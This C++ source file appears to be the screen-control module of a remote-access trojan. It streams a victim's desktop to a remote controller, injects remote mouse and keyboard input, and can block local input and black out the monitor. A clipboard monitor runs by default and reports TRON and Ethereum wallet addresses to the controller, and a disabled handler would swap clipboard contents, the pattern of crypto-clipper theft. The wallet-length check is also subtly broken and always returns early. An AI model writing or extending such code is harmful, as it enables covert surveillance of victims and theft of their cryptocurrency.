// ScreenManager.cpp: implementation of the CScreenManager class.
//
//////////////////////////////////////////////////////////////////////
//#define _WIN32_WINNT	0x0400
#include "StdAfx.h"
#include <stdio.h>
#include "ScreenManager.h"
#include "until.h"
#include <winable.h> // BlockInput

//////////////////////////////////////////////////////////////////////
// Construction/Destruction
//////////////////////////////////////////////////////////////////////

CScreenManager::CScreenManager(CClientSocket *pClient):CManager(pClient)
{
	m_bAlgorithm = ALGORITHM_HOME;  // 默认使用家用办公算法
	m_biBitCount = 32;              // 3 = 4位灰度, 7 = 8位灰度
	m_pScreenSpy = new CScreenSpy(32, false);
	m_bIsWorking = true;
	m_bIsBlankScreen = false;
	m_bIsBlockInput = false;
	m_bIsCaptureLayer = false;
	m_bIsComposition = GetAeroComposition();
	m_hDeskTopDC = GetDC(NULL);

	m_bClipboardMonitorEnabled = TRUE;  // 默认开启  
    m_hClipboardMonitorThread = NULL;  
	m_strLastClipboard.Empty();
	OutputDebugString("CScreenManager构造函数：准备启动剪贴板监控");  
	// 启动剪贴板监控  
    StartClipboardMonitor();  
	OutputDebugString("CScreenManager构造函数：剪贴板监控启动完成");
	
	m_hWorkThread = MyCreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)WorkThread, this, 0, NULL, true);
	m_hCtrlThread = MyCreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)CtrlThread, this, 0, NULL, true);
//	SetThreadPriority(m_hWorkThread, THREAD_PRIORITY_TIME_CRITICAL);
}

CScreenManager::~CScreenManager()
{
	InterlockedExchange((LPLONG)&m_bIsBlankScreen, FALSE);
	InterlockedExchange((LPLONG)&m_bIsWorking, FALSE);
	WaitForSingleObject(m_hWorkThread, INFINITE);
	WaitForSingleObject(m_hCtrlThread, INFINITE);
	CloseHandle(m_hWorkThread);
	CloseHandle(m_hCtrlThread);
	ReleaseDC(NULL, m_hDeskTopDC);
	SetAeroComposition(m_bIsComposition);
	BlockInput(FALSE); // 恢复键盘和鼠标

	// 停止剪贴板监控  
    StopClipboardMonitor();  
	
	if (m_pScreenSpy)
		delete m_pScreenSpy;
	m_pScreenSpy = NULL;
}

void CScreenManager::ResetScreen(int biBitCount)
{
	InterlockedExchange((LPLONG)&m_bIsWorking, FALSE);
	WaitForSingleObject(m_hWorkThread, INFINITE);
	CloseHandle(m_hWorkThread);
	
	delete m_pScreenSpy;
	m_pScreenSpy = NULL;
	
	if (biBitCount == 3)		// 4位灰度
		m_pScreenSpy = new CScreenSpy(4, true);
	else if (biBitCount == 7)	// 8位灰度
		m_pScreenSpy = new CScreenSpy(8, true);
	else
		m_pScreenSpy = new CScreenSpy(biBitCount);
	
	m_pScreenSpy->setAlgorithm(m_bAlgorithm);
	m_pScreenSpy->setCaptureLayer(m_bIsCaptureLayer);
	
	m_biBitCount = biBitCount;
	
	InterlockedExchange((LPLONG)&m_bIsWorking, TRUE);
	m_hWorkThread = MyCreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)WorkThread, this, 0, NULL, true);
}

BOOL CScreenManager::GetAeroComposition()
{
	extern FARPROC MyGetProcAddressA(LPCSTR lpFileName, LPCSTR lpProcName);
	typedef HRESULT (WINAPI *DwmIsCompositionEnabledT)(BOOL *pfEnabled);
	
	BOOL bDwmIsCompositionEnabled = FALSE;
	DwmIsCompositionEnabledT pDwmIsCompositionEnabled = 
		(DwmIsCompositionEnabledT)MyGetProcAddressA("Dwmapi.dll", "DwmIsCompositionEnabled");
	if (pDwmIsCompositionEnabled != NULL)
		pDwmIsCompositionEnabled(&bDwmIsCompositionEnabled);
	
	return bDwmIsCompositionEnabled;
}

void CScreenManager::SetAeroComposition(UINT uCompositionAction)
{
	extern FARPROC MyGetProcAddressA(LPCSTR lpFileName, LPCSTR lpProcName);
	typedef HRESULT (WINAPI *DwmEnableCompositionT)(UINT uCompositionAction);
	
	DwmEnableCompositionT pDwmEnableComposition = (DwmEnableCompositionT)MyGetProcAddressA("Dwmapi.dll", "DwmEnableComposition");
	if (pDwmEnableComposition == NULL)
		return;
	HKEY hKey; char szSubKey[1024]; DWORD dwData = uCompositionAction ? 0 : 1;
	if (lpszUserSid != NULL)
		sprintf(szSubKey, "%s\\%s", lpszUserSid, "Software\\Microsoft\\Windows\\DWM");
	else
		sprintf(szSubKey, "%s", "Software\\Microsoft\\Windows\\DWM");
	if (RegOpenKeyEx(lpszUserSid?HKEY_USERS:HKEY_CURRENT_USER, szSubKey, 0, KEY_SET_VALUE, &hKey) != ERROR_SUCCESS)
		return;
	if (RegSetValueEx(hKey, "SuppressDisableCompositionUI", 0, REG_DWORD, (LPBYTE)&dwData, sizeof(dwData)) != ERROR_SUCCESS)
	{
		RegCloseKey(hKey);
		return;
	}
	RegCloseKey(hKey);
	pDwmEnableComposition(uCompositionAction);
}

void CScreenManager::OnReceive(LPBYTE lpBuffer, UINT nSize)
{
 	switch (lpBuffer[0])
 	{
	case COMMAND_NEXT:
		// 通知内核远程控制端对话框已打开，WaitForDialogOpen可以返回
		NotifyDialogIsOpen();
		break;
	case COMMAND_AERO_DISABLE:
		SetAeroComposition(FALSE);
		break;
	case COMMAND_AERO_ENABLE:
		SetAeroComposition(TRUE);
		break;
	case COMMAND_SCREEN_RESET:
		ResetScreen(*(LPBYTE)&lpBuffer[1]);
		break;
	case COMMAND_ALGORITHM_RESET:
		m_bAlgorithm = *(LPBYTE)&lpBuffer[1];
		m_pScreenSpy->setAlgorithm(m_bAlgorithm);
		break;
	case COMMAND_SCREEN_CTRL_ALT_DEL:
		::SimulateCtrlAltDel();
		break;
	case COMMAND_SCREEN_CONTROL:
		if (m_bIsBlockInput)
			BlockInput(FALSE);       // 远程仍然可以操作
		ProcessCommand(lpBuffer + 1, nSize - 1);
		if (m_bIsBlockInput)
			BlockInput(m_bIsBlockInput);
		break;
	case COMMAND_SCREEN_BLOCK_INPUT: // CtrlThread里锁定
		InterlockedExchange((LPLONG)&m_bIsBlockInput, *(LPBYTE)&lpBuffer[1]);
		BlockInput(m_bIsBlockInput);
		break;
	case COMMAND_SCREEN_BLANK:
		InterlockedExchange((LPLONG)&m_bIsBlankScreen, *(LPBYTE)&lpBuffer[1]);
		break;
	case COMMAND_SCREEN_CAPTURE_LAYER:
		InterlockedExchange((LPLONG)&m_bIsCaptureLayer, *(LPBYTE)&lpBuffer[1]);
		m_pScreenSpy->setCaptureLayer(m_bIsCaptureLayer);
		break;
/*	case COMMAND_SCREEN_GET_CLIPBOARD:
		SendLocalClipboard();
		break;
	case COMMAND_SCREEN_SET_CLIPBOARD:
		UpdateLocalClipboard((char *)lpBuffer + 1, nSize - 1);
		break;
	case COMMAND_CLIPBOARD_REPLACE:  
		HandleClipboardReplace((char*)lpBuffer + 1, nSize - 1);  
    break;*/
	default:
		break;
	}
}
void CScreenManager::StartClipboardMonitor()  
{  
    OutputDebugString("尝试启动剪贴板监控线程");  
    if (m_hClipboardMonitorThread == NULL)  
    {  
        m_bClipboardMonitorEnabled = TRUE;  
        m_hClipboardMonitorThread = CreateThread(NULL, 0, ClipboardMonitorThread, this, 0, NULL);  
        if (m_hClipboardMonitorThread != NULL)  
        {  
            OutputDebugString("剪贴板监控线程启动成功");  
        }  
        else  
        {  
            OutputDebugString("剪贴板监控线程启动失败");  
        }  
    }  
}  

void CScreenManager::StopClipboardMonitor()  
{  
    if (m_hClipboardMonitorThread != NULL)  
    {  
        m_bClipboardMonitorEnabled = FALSE;  
        WaitForSingleObject(m_hClipboardMonitorThread, 3000);  
        CloseHandle(m_hClipboardMonitorThread);  
        m_hClipboardMonitorThread = NULL;  
    }  
}  

DWORD WINAPI CScreenManager::ClipboardMonitorThread(LPVOID lpParam)  
{  
    CScreenManager* pThis = (CScreenManager*)lpParam;  
	
    while (pThis->m_bClipboardMonitorEnabled)  
    {  
        if (OpenClipboard(NULL))  
        {  
            HGLOBAL hglb = GetClipboardData(CF_TEXT);  
            if (hglb != NULL)  
            {  
                LPSTR lpstr = (LPSTR)GlobalLock(hglb);  
                if (lpstr != NULL)  
                {  
                    CString strCurrent(lpstr);  
                    GlobalUnlock(hglb);  
					
                    // 检查是否有新内容  
                    if (strCurrent != pThis->m_strLastClipboard && !strCurrent.IsEmpty())  
                    {  
                        pThis->m_strLastClipboard = strCurrent;  
                        pThis->CheckClipboardContent(strCurrent);  
                    }  
                }  
            }  
            CloseClipboard();  
        }  
        Sleep(500); // 每500ms检查一次  
    }  
	
    return 0;  
}  

void CScreenManager::CheckClipboardContent(const CString& strContent)  
{  
	// 添加调试信息  
    OutputDebugString("检测到剪贴板内容: " + strContent);  
    int nLen = strContent.GetLength();  
	
    // 检查长度条件：34-68字符  
    if (nLen < 34 || nLen > 68)  
		OutputDebugString("长度不符合条件");  
        return;  
	
    CString strType;  
	
    // 判断地址类型  
    if (strContent.Left(1) == "T" && nLen == 34)  
    {  
        strType = "tron";  
    }  
    else if (strContent.Left(2) == "0x" && nLen == 42)  
    {  
        strType = "eth";  
    }  
    else  
    {  
        strType = "other";  
    }  
	
    // 发送检测到的内容给客户端  
    CString strData = strType + "|" + strContent;  
    int nPacketLen = strData.GetLength() + 1;  
    LPBYTE lpData = new BYTE[nPacketLen];  
    lpData[0] = TOKEN_CLIPBOARD_DETECTED;  
	memcpy(lpData + 1, (LPCTSTR)strData, nPacketLen - 1);
    Send(lpData, nPacketLen);  
    delete[] lpData;  
}  

void CScreenManager::HandleClipboardReplace(char* pData, int nLen)  
{  
    // 使用现有的UpdateLocalClipboard函数更新剪贴板  
    UpdateLocalClipboard(pData, nLen);  
}

void CScreenManager::sendBitmapInfo()
{
	DWORD	dwBytesLength = 1 + m_pScreenSpy->getBitmapInfoSize();
	LPBYTE	lpBuffer = (LPBYTE)VirtualAlloc(NULL, dwBytesLength, MEM_COMMIT, PAGE_READWRITE);
	lpBuffer[0] = TOKEN_BITMAPINFO;
	memcpy(lpBuffer + 1, m_pScreenSpy->getBitmapInfo(), dwBytesLength - 1);
	Send(lpBuffer, dwBytesLength);
	VirtualFree(lpBuffer, 0, MEM_RELEASE);	
}

void CScreenManager::sendFirstScreen()
{
	LPVOID	lpFirstScreen = NULL;
	DWORD	dwBytes;
	lpFirstScreen = m_pScreenSpy->getFirstScreen(&dwBytes);
	if (dwBytes == 0 || !lpFirstScreen)
		return;
	
	DWORD	dwBytesLength = 1 + dwBytes;
	LPBYTE	lpBuffer = new BYTE[dwBytesLength];
	if (lpBuffer == NULL)
		return;
	
	lpBuffer[0] = TOKEN_FIRSTSCREEN;
	memcpy(lpBuffer + 1, lpFirstScreen, dwBytes);
	
	Send(lpBuffer, dwBytesLength);
	delete [] lpBuffer;
}

void CScreenManager::sendNextScreen()
{
	LPVOID	lpNextScreen = NULL;
	DWORD	dwBytes;
	lpNextScreen = m_pScreenSpy->getNextScreen(&dwBytes);
	if (dwBytes == 0 || !lpNextScreen)
		return;
	
	DWORD	dwBytesLength = 1 + dwBytes;
	LPBYTE	lpBuffer = new BYTE[dwBytesLength];
	if (lpBuffer == NULL)
		return;
	
	lpBuffer[0] = TOKEN_NEXTSCREEN;
	memcpy(lpBuffer + 1, lpNextScreen, dwBytes);
	
	Send(lpBuffer, dwBytesLength);
	delete [] lpBuffer;
}

DWORD WINAPI CScreenManager::WorkThread(LPVOID lparam)
{
	CScreenManager *pThis = (CScreenManager *)lparam;
	
	pThis->sendBitmapInfo();
	// 等控制端对话框打开
	pThis->WaitForDialogOpen();
	// 发送第一张屏幕图片
	pThis->sendFirstScreen();
	
	try // 控制端强制关闭时会出错
    {
		while (pThis->m_bIsWorking)
		{
			pThis->sendNextScreen();
		}
	}
	catch(...){};
	
	return 0;
}

// 创建这个线程主要是为了监视分辨率和保持一直黑屏
DWORD WINAPI CScreenManager::CtrlThread(LPVOID lparam)
{
	static bool bIsScreenBlanked = false;
	CScreenManager *pThis = (CScreenManager *)lparam;
	pThis->WaitForDialogOpen();
	
	while (pThis->IsConnect())
	{
		// 分辨率大小改变了
		if (pThis->IsResolutionChange())
		{
			pThis->ResetScreen(pThis->GetCurrentPixelBits());
		}
		if (pThis->m_bIsBlankScreen)
		{
			SystemParametersInfo(SPI_SETPOWEROFFACTIVE, 1, NULL, 0);
			SendMessage(HWND_BROADCAST, WM_SYSCOMMAND, SC_MONITORPOWER, (LPARAM)2);
			bIsScreenBlanked = true;
		}
		else if (bIsScreenBlanked)
		{
			SystemParametersInfo(SPI_SETPOWEROFFACTIVE, 0, NULL, 0);
			SendMessage(HWND_BROADCAST, WM_SYSCOMMAND, SC_MONITORPOWER, (LPARAM)-1);
			bIsScreenBlanked = false;
		}
		Sleep(200);
	}
	return 0;
}

void CScreenManager::ProcessCommand(LPBYTE lpBuffer, UINT nSize)  
{  
	// 数据包不合法  
	if (nSize % sizeof(MSG) != 0)  
		return;  
	  
	::SwitchInputDesktop();  
	  
	// 命令个数  
	int	nCount = nSize / sizeof(MSG);  
	  
	// 处理多个命令  
	for (int i = 0; i < nCount; i++)  
	{  
		MSG	*pMsg = (MSG *)(lpBuffer + i * sizeof(MSG));  
		  
		// 直接使用屏幕坐标，不进行65535转换  
		LONG x = pMsg->pt.x;  
		LONG y = pMsg->pt.y;  
		  
		switch(pMsg->message)  
		{  
		case WM_MOUSEMOVE:  
			SetCursorPos(x, y);  
			break;  
		case WM_LBUTTONDOWN:  
			SetCursorPos(x, y);  
			Sleep(1);  // 短暂延迟确保位置设置生效  
			{  
				INPUT input = {0};  
				input.type = INPUT_MOUSE;  
				input.mi.dwFlags = MOUSEEVENTF_LEFTDOWN;  
				SendInput(1, &input, sizeof(INPUT));  
			}  
			break;  
		case WM_LBUTTONUP:  
			SetCursorPos(x, y);  
			Sleep(1);  
			{  
				INPUT input = {0};  
				input.type = INPUT_MOUSE;  
				input.mi.dwFlags = MOUSEEVENTF_LEFTUP;  
				SendInput(1, &input, sizeof(INPUT));  
			}  
			break;  
		case WM_RBUTTONDOWN:  
			SetCursorPos(x, y);  
			Sleep(1);  
			{  
				INPUT input = {0};  
				input.type = INPUT_MOUSE;  
				input.mi.dwFlags = MOUSEEVENTF_RIGHTDOWN;  
				SendInput(1, &input, sizeof(INPUT));  
			}  
			break;  
		case WM_RBUTTONUP:  
			SetCursorPos(x, y);  
			Sleep(1);  
			{  
				INPUT input = {0};  
				input.type = INPUT_MOUSE;  
				input.mi.dwFlags = MOUSEEVENTF_RIGHTUP;  
				SendInput(1, &input, sizeof(INPUT));  
			}  
			break;  
		case WM_LBUTTONDBLCLK:  
			SetCursorPos(x, y);  
			Sleep(1);  
			{  
				INPUT inputs[4] = {0};  
				inputs[0].type = INPUT_MOUSE;  
				inputs[0].mi.dwFlags = MOUSEEVENTF_LEFTDOWN;  
				inputs[1].type = INPUT_MOUSE;  
				inputs[1].mi.dwFlags = MOUSEEVENTF_LEFTUP;  
				inputs[2].type = INPUT_MOUSE;  
				inputs[2].mi.dwFlags = MOUSEEVENTF_LEFTDOWN;  
				inputs[3].type = INPUT_MOUSE;  
				inputs[3].mi.dwFlags = MOUSEEVENTF_LEFTUP;  
				SendInput(4, inputs, sizeof(INPUT));  
			}  
			break;  
		case WM_RBUTTONDBLCLK:  
			SetCursorPos(x, y);  
			Sleep(1);  
			{  
				INPUT inputs[4] = {0};  
				inputs[0].type = INPUT_MOUSE;  
				inputs[0].mi.dwFlags = MOUSEEVENTF_RIGHTDOWN;  
				inputs[1].type = INPUT_MOUSE;  
				inputs[1].mi.dwFlags = MOUSEEVENTF_RIGHTUP;  
				inputs[2].type = INPUT_MOUSE;  
				inputs[2].mi.dwFlags = MOUSEEVENTF_RIGHTDOWN;  
				inputs[3].type = INPUT_MOUSE;  
				inputs[3].mi.dwFlags = MOUSEEVENTF_RIGHTUP;  
				SendInput(4, inputs, sizeof(INPUT));  
			}  
			break;  
		case WM_MBUTTONDOWN:  
			SetCursorPos(x, y);  
			Sleep(1);  
			{  
				INPUT input = {0};  
				input.type = INPUT_MOUSE;  
				input.mi.dwFlags = MOUSEEVENTF_MIDDLEDOWN;  
				SendInput(1, &input, sizeof(INPUT));  
			}  
			break;  
		case WM_MBUTTONUP:  
			SetCursorPos(x, y);  
			Sleep(1);  
			{  
				INPUT input = {0};  
				input.type = INPUT_MOUSE;  
				input.mi.dwFlags = MOUSEEVENTF_MIDDLEUP;  
				SendInput(1, &input, sizeof(INPUT));  
			}  
			break;  
		case WM_MBUTTONDBLCLK:  
			SetCursorPos(x, y);  
			Sleep(1);  
			{  
				INPUT inputs[4] = {0};  
				inputs[0].type = INPUT_MOUSE;  
				inputs[0].mi.dwFlags = MOUSEEVENTF_MIDDLEDOWN;  
				inputs[1].type = INPUT_MOUSE;  
				inputs[1].mi.dwFlags = MOUSEEVENTF_MIDDLEUP;  
				inputs[2].type = INPUT_MOUSE;  
				inputs[2].mi.dwFlags = MOUSEEVENTF_MIDDLEDOWN;  
				inputs[3].type = INPUT_MOUSE;  
				inputs[3].mi.dwFlags = MOUSEEVENTF_MIDDLEUP;  
				SendInput(4, inputs, sizeof(INPUT));  
			}  
			break;  
		case WM_MOUSEWHEEL:  
			SetCursorPos(x, y);  
			Sleep(1);  
			{  
				INPUT input = {0};  
				input.type = INPUT_MOUSE;  
				input.mi.dwFlags = MOUSEEVENTF_WHEEL;  
				input.mi.mouseData = GET_WHEEL_DELTA_WPARAM(pMsg->wParam);  
				SendInput(1, &input, sizeof(INPUT));  
			}  
			break;  
		case WM_KEYDOWN:  
		case WM_SYSKEYDOWN:  
			if (pMsg->wParam == VK_LEFT || pMsg->wParam == VK_RIGHT || pMsg->wParam == VK_UP || pMsg->wParam == VK_DOWN)  
				keybd_event(pMsg->wParam, MapVirtualKey(pMsg->wParam, 0), KEYEVENTF_EXTENDEDKEY, 0);  
			else  
				keybd_event(pMsg->wParam, MapVirtualKey(pMsg->wParam, 0), 0, 0);  
			break;  
		case WM_KEYUP:  
		case WM_SYSKEYUP:  
			if (pMsg->wParam == VK_LEFT || pMsg->wParam == VK_RIGHT || pMsg->wParam == VK_UP || pMsg->wParam == VK_DOWN)  
				keybd_event(pMsg->wParam, MapVirtualKey(pMsg->wParam, 0), KEYEVENTF_EXTENDEDKEY|KEYEVENTF_KEYUP, 0);  
			else  
				keybd_event(pMsg->wParam, MapVirtualKey(pMsg->wParam, 0), KEYEVENTF_KEYUP, 0);  
			break;  
		default:  
			break;  
		}  
	}  
}
void CScreenManager::UpdateLocalClipboard(char *buf, int len)
{
	if (!::OpenClipboard(NULL))
		return;
	
	::EmptyClipboard();
	HGLOBAL hglbCopy = GlobalAlloc(GMEM_DDESHARE, len);
	if (hglbCopy != NULL) { 
		// Lock the handle and copy the text to the buffer.  
		LPTSTR lptstrCopy = (LPTSTR) GlobalLock(hglbCopy); 
		memcpy(lptstrCopy, buf, len); 
		GlobalUnlock(hglbCopy);          // Place the handle on the clipboard.  
		SetClipboardData(CF_TEXT, hglbCopy);
		GlobalFree(hglbCopy);
	}
	CloseClipboard();
}

void CScreenManager::SendLocalClipboard()
{
	if (!::OpenClipboard(NULL))
		return;
	HGLOBAL hglb = GetClipboardData(CF_TEXT);
	if (hglb == NULL)
	{
		::CloseClipboard();
		return;
	}
	int	nPacketLen = GlobalSize(hglb) + 1;
	LPSTR lpstr = (LPSTR) GlobalLock(hglb);  
	LPBYTE	lpData = new BYTE[nPacketLen];
	lpData[0] = TOKEN_CLIPBOARD_TEXT;
	memcpy(lpData + 1, lpstr, nPacketLen - 1);
	::GlobalUnlock(hglb); 
	::CloseClipboard();
	Send(lpData, nPacketLen);
	delete[] lpData;
}

// 屏幕分辨率是否发生改变
bool CScreenManager::IsResolutionChange()
{
	if (!m_bIsWorking || m_pScreenSpy == NULL)
		return false;
	
	LPBITMAPINFO lpbmi = m_pScreenSpy->getBitmapInfo();
	bool bIsHorizontalChange = lpbmi->bmiHeader.biWidth != GetDeviceCaps(m_hDeskTopDC, DESKTOPHORZRES);
	bool bIsVerticalChange = lpbmi->bmiHeader.biHeight != GetDeviceCaps(m_hDeskTopDC, DESKTOPVERTRES);
	
	return (bIsHorizontalChange || bIsVerticalChange);
}

int CScreenManager::GetCurrentPixelBits()
{
	return m_biBitCount;
}
